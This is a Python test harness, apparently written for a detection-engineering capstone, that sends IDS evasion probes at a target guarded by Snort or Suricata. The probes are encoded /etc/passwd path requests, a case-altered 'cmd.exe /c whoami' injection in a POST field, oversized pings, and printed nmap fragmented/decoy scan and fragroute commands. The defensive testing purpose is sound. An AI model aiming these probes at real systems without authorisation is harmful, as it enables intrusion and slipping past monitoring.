#!/usr/bin/env python3
"""
Automated Evasion & Detection Evaluation Script
Author: Detection Engineering Capstone
Runs from Kali Linux or test runner against target protected by Snort/Suricata
"""
import sys
import time
import argparse
import subprocess

try:
    import requests
except ImportError:
    print("[!] 'requests' module not found. Install via: pip install requests")
    sys.exit(1)

def run_test(name, func):
    print(f"\n[*] Executing Test: {name}")
    try:
        success = func()
        print(f"    [+] Dispatched successfully.")
        return success
    except Exception as e:
        print(f"    [-] Execution error: {e}")
        return False

def main():
    parser = argparse.ArgumentParser(description="IDS/IPS Evasion Test Matrix Runner")
    parser.add_argument("--target", required=True, help="Target IP or hostname")
    parser.add_argument("--port", default=80, type=int, help="Target Web Port (default: 80)")
    args = parser.parse_args()

    base_url = f"http://{args.target}:{args.port}"

    print("=" * 65)
    print(" IDS/IPS EVASION & DETECTION AUTOMATION HARNESS")
    print(f" Target: {base_url}")
    print("=" * 65)

    # 1. Baseline Cleartext
    run_test("TC-01: Baseline Plaintext /etc/passwd", lambda: requests.get(f"{base_url}/etc/passwd", timeout=3))
    time.sleep(1)

    # 2. URL Hex Encoding
    run_test("TC-02: URL Hex-Encoded %2f%65%74%63%2f%70%61%73%73%77%64", 
             lambda: requests.get(f"{base_url}/%2f%65%74%63%2f%70%61%73%73%77%64", timeout=3))
    time.sleep(1)

    # 3. Double URL Encoding
    run_test("TC-03: Double URL-Encoded %252f%2565...", 
             lambda: requests.get(f"{base_url}/%252f%2565%2574%2563%252f%2570%2561%2573%2573%2577%2564", timeout=3))
    time.sleep(1)

    # 4. Path Traversal Canonicalization
    run_test("TC-04: Canonical Path Traversal /././etc/passwd", 
             lambda: requests.get(f"{base_url}/././etc/passwd", timeout=3))
    time.sleep(1)

    # 5. POST body command execution with casing
    run_test("TC-05: Case-Altered Command Injection (cMd.ExE)", 
             lambda: requests.post(f"{base_url}/login", data={"cmd": "cMd.ExE /c whoami"}, timeout=3))
    time.sleep(1)

    # 6. ICMP Standard vs Oversized
    run_test("TC-06: Standard ICMP Ping (56 bytes payload)", 
             lambda: subprocess.run(["ping", "-c", "2", "-s", "56", args.target], stdout=subprocess.DEVNULL).returncode == 0)
    time.sleep(1)

    run_test("TC-07: Oversized ICMP Ping (128 bytes payload)", 
             lambda: subprocess.run(["ping", "-c", "2", "-s", "128", args.target], stdout=subprocess.DEVNULL).returncode == 0)
    time.sleep(1)

    # 7. Nmap SYN Scans
    print("\n[*] To execute network layer evasion from Kali:")
    print(f"    a) Fragmented SYN Scan:    nmap -sS -f {args.target}")
    print(f"    b) Decoy SYN Scan:         nmap -sS -D RND:5 {args.target}")
    print(f"    c) Fragroute Segmentation: fragroute -f fragroute.conf {args.target}")

    print("\n" + "=" * 65)
    print(" [✓] Test suite completed. Inspect Snort logs for alert comparison.")
    print("=" * 65)

if __name__ == "__main__":
    main()
